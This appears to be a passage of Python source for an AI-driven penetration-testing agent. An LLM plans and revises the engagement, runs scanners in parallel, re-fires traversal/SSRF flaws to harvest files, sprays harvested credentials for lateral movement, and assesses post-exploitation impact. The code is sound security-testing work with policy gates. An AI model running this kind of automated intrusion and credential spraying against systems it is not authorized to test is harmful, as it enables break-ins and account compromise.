    mods = [m for m, _ in frontier]
    reasons = {m: r for m, r in frontier}
    tool_mods = [m for m in mods if MODULES[m][1] not in ("__builtin__", "__apiscan__")]
    res_map = (_parallel_tool_runs(tool_mods, url, host, allow_internal, cookies, authz, attempts)
               if tool_mods else {})
    out = []
    for m in sorted(mods, key=lambda x: PHASE_ORDER.index(MODULES[x][0])):
        recs, hits = _run_module(m, url, host, allow_internal, reasons.get(m, ""), client, lang,
                                 cookies, attempts=attempts, authz=authz, fast=fast,
                                 pre_res=res_map.get(m))
        out.append((m, reasons.get(m, ""), recs, hits))
    return out


_REPLAN_SYS = (_EXPERT +
    "New evidence has arrived mid-engagement. Given YOUR ORIGINAL PLAN and the NEW EVIDENCE, "
    "REVISE the plan under three '## ' headings: '## What changed' (what the evidence changes), "
    "'## Priority path now' (which attack path leads and why), and '## Next moves' (concrete tools + "
    "what would confirm impact). Keep what still holds; drop what the evidence killed. <=200 words. "
    "No preamble. " + _PLAN_FMT)


def _replan(client, url, host, plan, attempts, lang="en", prior_profile=""):
    """One focused plan revision when the engagement turns up a real finding, so
    the strategy adapts to what was actually discovered instead of staying frozen
    at the first-look plan. Returns the revised plan text (or the original on failure)."""
    if not (client and client.online):
        return plan
    digest = untrusted.wrap(_evidence_digest(attempts or [], host, lang), "scan evidence")
    user = (f"Target: {url} (host {host})\n\nYOUR ORIGINAL PLAN:\n{(plan or '')[:6000]}\n\n"
            f"NEW EVIDENCE gathered so far this run:\n{digest}\n")
    if prior_profile:
        user += "\nPRIOR INTELLIGENCE:\n" + untrusted.wrap(prior_profile.strip()[:4000], "prior intelligence") + "\n"
    out = client.complete(_REPLAN_SYS + _lang_suffix(lang), user,
                          temperature=ANALYTIC_TEMP, max_tokens=2048)
    return out.strip() or plan


def _validate(client, host, attempts, lang="en", impact="") -> str:
    allf = [f for a in attempts for f in a.findings]
    if not allf:
        return ""
    brief = "\n".join(
        f"- [{f.get('severity')}] {f.get('title')} ({f.get('owasp','')}) "
        f"evidence: {str(f.get('evidence',''))[:80]}" for f in allf[:40])
    user = f"Host: {host}\nFindings:\n{untrusted.wrap(brief, 'findings from tool output')}"
    if impact:
        user += "\n\nPOST-EXPLOITATION IMPACT ASSESSMENT (realised impact of the proven foothold):\n" \
                + impact.strip()[:2000]
    return client.complete(_VAL_SYS + _lang_suffix(lang), user,
                           temperature=ANALYTIC_TEMP, max_tokens=1536).strip()


_IMPACT_SYS = (_EXPERT +
    "POST-EXPLOITATION IMPACT ASSESSMENT. The confirmed findings below are the foothold already achieved. "
    "Reason — READ-ONLY, no further intrusion — about the REAL impact: what an attacker now reaches "
    "(accounts, data stores, secrets, source, internal systems), the realistic privilege-escalation and "
    "LATERAL-MOVEMENT paths from this foothold, the blast radius and business impact, and the concrete "
    "read-only checks that would confirm each (e.g. enumerate DB schema, list reachable hosts, read a "
    "config). Reason only from the ACTUAL findings; if nothing is genuinely exploitable, say the foothold "
    "is limited and why. Use these '## ' headings: '## Reached' (what the foothold already gives), "
    "'## Escalation & lateral paths', '## Blast radius & business impact', '## Read-only validation next'. "
    "<=240 words. No preamble. " + _PLAN_FMT)


def _impact(client, host, attempts, lang="en") -> str:
    """Post-exploitation impact assessment: from the CONFIRMED findings, reason
    (read-only) about what the foothold reaches, escalation/lateral paths and the
    blast radius — the step that turns 'exploitable' into 'business impact'. Empty
    when offline or when nothing material was confirmed."""
    conf = [f for a in attempts for f in (getattr(a, "findings", None) or [])
            if f.get("severity") in ("critical", "high", "medium")]
    if not (client and client.online and conf):
        return ""
    brief = "\n".join(f"- [{f.get('severity')}] {f.get('title')} — {str(f.get('evidence',''))[:130]}"
                      for f in conf[:30])
    out = client.complete(_IMPACT_SYS + _lang_suffix(lang),
                          f"Host: {host}\nConfirmed findings:\n{untrusted.wrap(brief, 'findings from tool output')}",
                          temperature=ANALYTIC_TEMP, max_tokens=2048)
    return out.strip()


_INTERP_SYS = (
    _EXPERT + "Summarise ONE tool's result for the live feed in a SINGLE short sentence (<=22 words): "
    "what it found and why it matters (exploitability / chaining), or that nothing notable turned up. "
    "Terse and scannable. No preamble, no raw output, no markdown, no bullet points, no restating the tool name.")


def _lang_suffix(lang: str) -> str:
    """Make the LLM answer in the operator's UI language."""
    if lang == "zh":
        return ("\n\nIMPORTANT: Write your ENTIRE response in Simplified Chinese (简体中文) — "
                "every sentence, including technical explanations. Do not answer in English.")
    return ""


def _interpret(client, mod, res, lang="en") -> str:
    """Ask the LLM for a short, human-readable conclusion of one tool's output,
    so the operator doesn't just dump raw nmap/nuclei/ffuf text at the user.

    Cost guard: a step that found NOTHING carries nothing to explain, and such
    steps dominate a run (most tools come up empty) — each one is a serialised,
    slow LLM round-trip. So we skip the call whenever there is no finding and let
    the deterministic one-liner stand; the spend goes only where it is worth it,
    on the attempts that actually found something. This is the single biggest
    lever on run time: it removes most of the per-attempt LLM calls."""
    if not (client and client.online):
        return ""
    findings = res.get("findings", []) or []
    if not findings:
        return ""
    name = MODULE_META.get(mod, (mod, mod))[0]
    obs = res.get("observations", []) or []
    fbrief = "; ".join(f"{f.get('severity')}: {f.get('title')}" for f in findings[:12]) \
        or "no confirmed findings"
    obrief = untrusted.wrap("\n".join(obs[:16])[:800], "tool output")
    out = client.complete(
        _INTERP_SYS + _lang_suffix(lang),
        f"Tool: {name}\nConfirmed findings: {fbrief}\nObservations:\n{obrief}\n\n"
        "Give the one-sentence takeaway.",
        temperature=ANALYTIC_TEMP, max_tokens=160)
    return out.strip()


def _scan_discovered(res, allow_internal, lang="en", cookies="", authz=""):
    """Actively scan the endpoints/pages that jsendpoints discovered: fingerprint
    them (httpx — may reveal PHP / X-Powered-By on the real backend) and vuln-scan
    them (nuclei, with its PHP/CVE templates). This is how we reach the backend
    attack surface that a SPA hides behind its frontend."""
    disc = list(dict.fromkeys((res.get("endpoints") or []) + (res.get("pages") or [])))[:50]
    if not disc:
        return []
    zh = lang == "zh"
    out = []
    hres = _gated_run("httpx", disc[0], options={"targets": disc},
                            allow_internal=allow_internal, cookies=cookies, auth_header=authz)
    ha = _attempt_from_tool("probe_httpx", "fingerprint", hres, lang)
    ha.technique = (f"httpx 指纹：已发现的 {len(disc)} 个接口/页面" if zh
                    else f"httpx fingerprint of {len(disc)} discovered endpoints/pages")
    out.append(ha)
    nres = _gated_run("nuclei", disc[0], options={"targets": disc},
                            allow_internal=allow_internal, cookies=cookies, auth_header=authz)
    na = _attempt_from_tool("vuln_nuclei", "vuln", nres, lang)
    na.technique = (f"Nuclei 扫描：已发现的 {len(disc)} 个接口/页面" if zh
                    else f"Nuclei scan of {len(disc)} discovered endpoints/pages")
    out.append(na)
    return out


def _run_module(mod, url, host, allow_internal, reason, client=None, lang="en", cookies="",
                attempts=None, authz="", fast=None, pre_res=None):
    """Run one module, attaching the LLM's reasoning for choosing it (as a step
    note) and a plain-language conclusion of the output (as the rationale).
    `attempts` (prior results) seeds tools like searchsploit that need context.
    `pre_res` is a tool result already fetched by the parallel worker pool (the
    frontier executor) — when given, the subprocess/network wait has happened in
    a worker thread, so we skip the serial tool run and just build from it."""
    phase, tool = MODULES[mod]
    out = []
    if tool == "__builtin__":
        out = _web_probe_attempts(url, lang, cookies, authz, allow_internal)
        hits = sum(1 for a in out if a.success)
    elif tool == "__apiscan__":
        from . import policy
        # API audits (BOLA / data-exposure probing) are active-tier; gate them
        # so a passive-only run doesn't quietly probe the API surface.
        maxt = policy.max_tier()
        if not policy.allowed("active", maxt):
            note = ("策略限制：API 审计属 “active” 动作层，本次运行上限为 "
                    f"“{maxt}”，未执行（非漏洞缺失）。" if lang == "zh"
                    else f"policy-gated: API audit is action tier 'active', this run's ceiling is "
                         f"'{maxt}' — not executed (absence of a finding here is NOT a clean result).")
            out = [AttemptRec("api-surface", f"Enumerate the API surface of {url}",
                              [StepRec("note", "api_scan (policy-gated)", note, "discovery: api_scan")],
                              False, 0.0, rationale=note, phase="discovery")]
            hits = 0
        else:
            out = _api_attempts(url, lang, cookies, authz, allow_internal)
            hits = sum(1 for a in out if a.success)
    else:
        if pre_res is not None:
            res = pre_res
        else:
            tgt, opts = _tool_invocation(tool, url, host, attempts)
            res = _gated_run(tool, tgt, options=opts, allow_internal=allow_internal,
                                   cookies=cookies, auth_header=authz)
        a = _attempt_from_tool(mod, phase, res, lang)
        if a.steps and reason:
            a.steps[0].note = f"AI chose this — {reason} · " + a.steps[0].note
        concl = _interpret(fast or client, mod, res, lang)
        if concl:
            a.rationale = concl
        elif reason:
            a.rationale = f"Rationale: {reason} | " + (a.rationale or "")
        out = [a]
        hits = len(res.get("findings", []) or [])
        if tool == "jsendpoints":   # scan the discovered backend surface
            for sa in _scan_discovered(res, allow_internal, lang, cookies, authz):
                out.append(sa)
                hits += len((sa.findings or []))
    return out, hits


def _parallel_tool_runs(mods, url, host, allow_internal, cookies, authz, attempts=None) -> dict:
    """Run several independent modules' tool invocations CONCURRENTLY, returning
    {mod: result}. Only the subprocess/network wait overlaps; attempt building and
    emission stay with the caller (single-threaded), so the shared DB session and
    the attempts list are never WRITTEN from a worker thread. `attempts` is only
    READ (by _tool_invocation, e.g. searchsploit's service terms) and the batch is
    launched after the prior phase's emission completes, so the list is stable."""
    import concurrent.futures as cf
    results: dict[str, dict] = {}

    def _work(mod):
        _, tool = MODULES[mod]
        tgt, opts = _tool_invocation(tool, url, host, attempts)
        return mod, _gated_run(tool, tgt, options=opts, allow_internal=allow_internal,
                                     cookies=cookies, auth_header=authz)

    workers = max(1, min(len(mods), config.PARALLEL_WORKERS))
    with cf.ThreadPoolExecutor(max_workers=workers) as ex:
        for fut in cf.as_completed([ex.submit(_work, m) for m in mods]):
            try:
                m, res = fut.result()
                results[m] = res
            except Exception:
                pass
    return results


def _available_modules(host):
    """All modules the runner can actually execute now (tool present), filtered to
    the target type. Falls back to the full set if the runner can't be queried —
    unavailable tools degrade gracefully to a 'not available' attempt anyway."""
    try:
        avail = set(tools_client.available().keys())
    except Exception:
        avail = set()
    pool = [m for m, (_, tool) in MODULES.items()
            if tool == "__builtin__" or not avail or tool in avail]
    return _select_for_target(pool, host)


def _artifact_gate(mods):
    """Gate the supply-chain (trivy) module on the campaign artifact: include it
    when an image/repo artifact is configured, drop it otherwise — so it never
    runs as a no-op against an ordinary web target, and is always reachable when
    an artifact IS set (even if the operator didn't preselect it)."""
    art = current_artifact.get()
    mods = [m for m in mods if m != "supplychain_trivy"]
    if art:
        mods.append("supplychain_trivy")
    return mods


def _agentic_engagement(client, url, host, selected, allow_internal, max_steps,
                        on_attempt=None, cancelled=None, lang="en", cookies="", authz="",
                        prior_profile="", relogin=None, verify_url="", fast=None):
    # `fast` runs the mechanical loop calls (next-action, interpret); the deep
    # reasoning stays on `client`. Unset → the primary client, i.e. no routing.
    fast = fast or client
    attempts: list[AttemptRec] = []
    # Keep the authenticated session fresh across a long run (see _REAUTH_INTERVAL).
    _last_auth = [time.time()]
    def _refresh():
        nonlocal cookies, authz
        if not relogin or time.time() - _last_auth[0] < _REAUTH_INTERVAL:
            return
        _last_auth[0] = time.time()
        cookies, authz, rec = _reauth_if_expired(relogin, verify_url, cookies, authz,
                                                 allow_internal, host)
        if rec is not None:
            _emit(attempts, rec, on_attempt)
    # Coverage floor: every module you selected runs. Candidate pool: the whole
    # available toolbox, so the LLM can adaptively pull in a deeper capability the
    # evidence calls for — beyond what was preselected.
    selected_mods = _artifact_gate(_select_for_target([m for m in MODULES if m in selected] or list(MODULES), host))
    candidates = _artifact_gate(_available_modules(host))
    for m in selected_mods:            # ensure selection is always a candidate
        if m not in candidates:
            candidates.append(m)

    # 1) PLAN — the LLM writes the strategy from the full catalog + prior intel.
    #    This is a LIVING plan: it is a single engagement-plan entry that is revised
    #    in place as findings come in (see the re-plan below), so the strategy stays
    #    dynamic without ever showing a second plan.
    base_plan = _plan(client, url, host, candidates, lang, prior_profile)
    plan_txt = base_plan
    plan_rec = AttemptRec("engagement-plan", f"Plan an authorized assessment of {host}",
                          [StepRec("plan", f"target={url}  scope-host={host}", base_plan,
                                   "AI operator plan")], False, 0.0, phase="plan")
    _emit(attempts, plan_rec, on_attempt)

    run_set: set[str] = set()
    ran: list[tuple[str, int]] = []
    decisions: list[dict] = []   # working memory: what the agent chose, why, payoff
    revisions: list[tuple[str, str]] = []    # (module, revision text) appended to the one plan
    _MAX_REVISIONS = 3           # bound the number of re-plans (cost guard)

    # 1b) PARALLEL RECON — fire every independent recon/fingerprint gatherer at
    #     once. They are read-only collectors with no ordering dependency, so
    #     overlapping their subprocess/network waits collapses the slowest phase
    #     with no loss of adaptivity: the deeper discovery/vuln/exploit choices
    #     still go through the closed loop below, now seeded with full recon.
    # nmap is held back from the parallel batch so it can run AFTER naabu and
    # scan exactly the ports naabu found open (service/version chaining).
    pre = [m for m in candidates
           if MODULES[m][0] in ("recon", "fingerprint") and MODULES[m][1] != "__builtin__"
           and m != "recon_nmap"]
    if pre and not (cancelled and cancelled()):
        res_map = _parallel_tool_runs(pre, url, host, allow_internal, cookies, authz)
        for mod in sorted(pre, key=lambda m: PHASE_ORDER.index(MODULES[m][0])):
            res = res_map.get(mod)
            if res is None:
                continue
            a = _attempt_from_tool(mod, MODULES[mod][0], res, lang)
            concl = _interpret(fast, mod, res, lang)
            if concl:
                a.rationale = concl
            if a.steps:
                tag = "并行侦察 · " if lang == "zh" else "parallel recon · "
                a.steps[0].note = tag + (a.steps[0].note or "")
            _emit(attempts, a, on_attempt)
            run_set.add(mod)
            ran.append((mod, len(res.get("findings", []) or [])))

    # naabu → nmap: now that recon has found the open ports, run nmap -sV against
    # exactly those (via _tool_invocation reading the discovered ports), instead
    # of a blind top-200 sweep.
    if ("recon_nmap" in candidates and "recon_nmap" not in run_set
            and not (cancelled and cancelled())):
        recs, hits = _run_module("recon_nmap", url, host, allow_internal,
                                 "service/version detection on discovered open ports",
                                 client, lang, cookies, attempts=attempts, authz=authz, fast=fast)
        for a in recs:
            _emit(attempts, a, on_attempt)
        run_set.add("recon_nmap")
        ran.append(("recon_nmap", hits))

    # 1c) PARALLEL DISCOVERY + VULN — these scanners are independent of each other
    #     and don't need the closed loop's adaptivity, so fire them concurrently
    #     (like recon) instead of one-per-step with an LLM pick each. This cuts both
    #     tool serialisation AND a next_action round-trip per module. They read the
    #     recon evidence (searchsploit's terms), so this runs after the recon batch
    #     + nmap, when `attempts` is stable. Targeted adaptivity is kept for the
    #     EXPLOIT phase below, where picking the right tool actually matters.
    mid = [m for m in candidates
           if MODULES[m][0] in ("discovery", "vuln")
           and MODULES[m][1] not in ("__builtin__", "__apiscan__") and m not in run_set]
    if mid and not (cancelled and cancelled()):
        res_map = _parallel_tool_runs(mid, url, host, allow_internal, cookies, authz, attempts)
        for mod in sorted(mid, key=lambda m: PHASE_ORDER.index(MODULES[m][0])):
            res = res_map.get(mod)
            if res is None:
                continue
            a = _attempt_from_tool(mod, MODULES[mod][0], res, lang)
            concl = _interpret(fast, mod, res, lang)
            if concl:
                a.rationale = concl
            if a.steps:
                tag = "并行扫描 · " if lang == "zh" else "parallel scan · "
                a.steps[0].note = tag + (a.steps[0].note or "")
            _emit(attempts, a, on_attempt)
            run_set.add(mod)
            ran.append((mod, len(res.get("findings", []) or [])))

    # 2) CLOSED LOOP (planner / worker + intent frontier) — each round the planner
    #    re-reads the evidence and emits a FRONTIER: a set of INDEPENDENT modules
    #    that can run concurrently now (or declares the engagement complete). The
    #    worker pool overlaps their tool waits; the new evidence wakes the planner
    #    for the next round. Frontier size 1 degrades to the old single-pick loop.
    #    Guards: the selection is always covered before a "done" is honoured, and a
    #    step budget bounds adaptive exploration.
    budget = max(max_steps, len(selected_mods))
    while budget > 0:
        if cancelled and cancelled():
            break
        _refresh()
        uncovered = [m for m in selected_mods if m not in run_set]
        remaining = [m for m in candidates if m not in run_set]
        if not remaining:
            break
        cap = max(1, min(config.MAX_FRONTIER, budget, len(remaining)))
        plan_res = _plan_frontier(fast, url, host, remaining, ran, attempts, prior_profile,
                                  plan_txt, decisions, cap)
        done = bool(plan_res.get("done"))
        # Build the frontier: valid, not-yet-run, de-duped intents, capped. An
        # LLM pick beyond the operator's selection is labelled "adaptive".
        frontier: list[tuple[str, str]] = []
        seen: set[str] = set()
        for it in (plan_res.get("intents") or []):
            m = (it.get("module") or "").strip()
            r = (it.get("reason") or "").strip()
            if m in candidates and m not in run_set and m not in seen:
                if m not in selected_mods:
                    r = ("adaptive (pulled in from evidence): " + r) if r else \
                        "adaptive: pulled in based on evidence"
                frontier.append((m, r))
                seen.add(m)
            if len(frontier) >= cap:
                break
        if not frontier:                      # planner gave nothing usable this round
            if done and not uncovered:
                break                         # complete AND selection covered → stop
            pool = uncovered or remaining
            m = sorted(pool, key=lambda x: PHASE_ORDER.index(MODULES[x][0]))[0]
            frontier = [(m, "coverage floor: selected module not yet run" if done
                         else "next phase in order")]
        for m, _r in frontier:
            run_set.add(m)
        budget -= len(frontier)

        # WORKERS — overlap the frontier's tool waits; build/emit serially.
        tag = ("并行前沿 · " if lang == "zh" else "frontier · ") if len(frontier) > 1 else ""
        batch_hits, last_hit_mod = 0, None
        for m, reason, recs, hits in _run_frontier(client, fast, frontier, url, host,
                                                   allow_internal, cookies, authz, attempts, lang):
            for a in recs:
                if tag and a.steps:
                    a.steps[0].note = tag + (a.steps[0].note or "")
                _emit(attempts, a, on_attempt)
            ran.append((m, hits))
            decisions.append({"mod": m, "reason": reason, "hits": hits})
            batch_hits += hits
            if hits:
                last_hit_mod = m

        # 2a) DYNAMIC RE-PLAN — a new finding changes the picture, so revise the
        #     strategy and APPEND the adjustment as a new phase to the SAME plan
        #     (updated in place — still one engagement-plan, now evolving). Once per
        #     frontier that produced findings, bounded to _MAX_REVISIONS.
        if batch_hits and len(revisions) < _MAX_REVISIONS and not (cancelled and cancelled()):
            rev = _replan(client, url, host, plan_txt, attempts, lang, prior_profile)
            if rev:
                revisions.append((last_hit_mod, rev))
                def _rev_hdr(i, m):
                    return (f"\n\n## ⟳ 计划调整 {i}（{m} 发现后）\n" if lang == "zh"
                            else f"\n\n## ⟳ Plan revision {i} (after a finding via {m})\n")
                plan_txt = base_plan + "".join(
                    _rev_hdr(i + 1, m) + r for i, (m, r) in enumerate(revisions))
                plan_rec.steps[0].response = plan_txt
                plan_rec.steps[0].note = (f"AI operator plan · {len(revisions)} 次动态调整" if lang == "zh"
                                          else f"AI operator plan · {len(revisions)} dynamic revision(s)")
                if on_attempt:          # re-emit the SAME record → engine updates it in place
                    try:
                        on_attempt(plan_rec)
                    except Exception:
                        pass

    # 2a1) POST-EXPLOITATION — refire a confirmed vector (traversal/SSRF) to pull
    #      more files/metadata for impact evidence; harvested content feeds 2a2.
    for a in _postexploit_harvest(url, attempts, allow_internal, lang):
        _emit(attempts, a, on_attempt)

    # 2a2) LATERAL MOVEMENT — spray every harvested credential against the
    #      discovered auth services it has not been tried on (world-model chaining).
    for a in _credential_propagation(host, attempts, allow_internal, lang):
        _emit(attempts, a, on_attempt)

    # 2b) AUTO-VERIFY — for EVERY discovered vuln (not just PHP), actively try to
    #     confirm it with a benign PoC; scanner-only CVEs are flagged for manual work.
    for a in _exploit_verification(url, attempts, lang, cookies, authz, allow_internal):
        _emit(attempts, a, on_attempt)

    # 2c) POST-EXPLOITATION — turn the confirmed foothold into realised business
    #     impact: what it reaches, escalation/lateral paths, blast radius (read-only).
    imp = _impact(client, host, attempts, lang)
    if imp:
        _emit(attempts, AttemptRec("post-exploitation", f"Assess realised impact for {host}",
                                   [StepRec("report", "post-exploitation impact assessment", imp,
                                            "AI operator impact")], False, 0.0, phase="postexploit"), on_attempt)

    # 3) VALIDATE — the LLM reviews the findings (true positives / FPs / priorities).
    val = _validate(client, host, attempts, lang, impact=imp)
    if val:
        _emit(attempts, AttemptRec("validation", f"Validate findings for {host}",
                                   [StepRec("report", "LLM validation of findings", val,
                                            "AI operator validation")], False, 0.0, phase="validate"), on_attempt)

    # 4) SUMMARY — executive summary.
    summary = _summary(client, host, attempts, lang, impact=imp)
    _emit(attempts, AttemptRec("engagement-summary", f"Summarise findings for {host}",
                               [StepRec("report", "executive summary", summary,
                                        "AI operator summary")], False, 0.0, phase="report"), on_attempt)
    return attempts
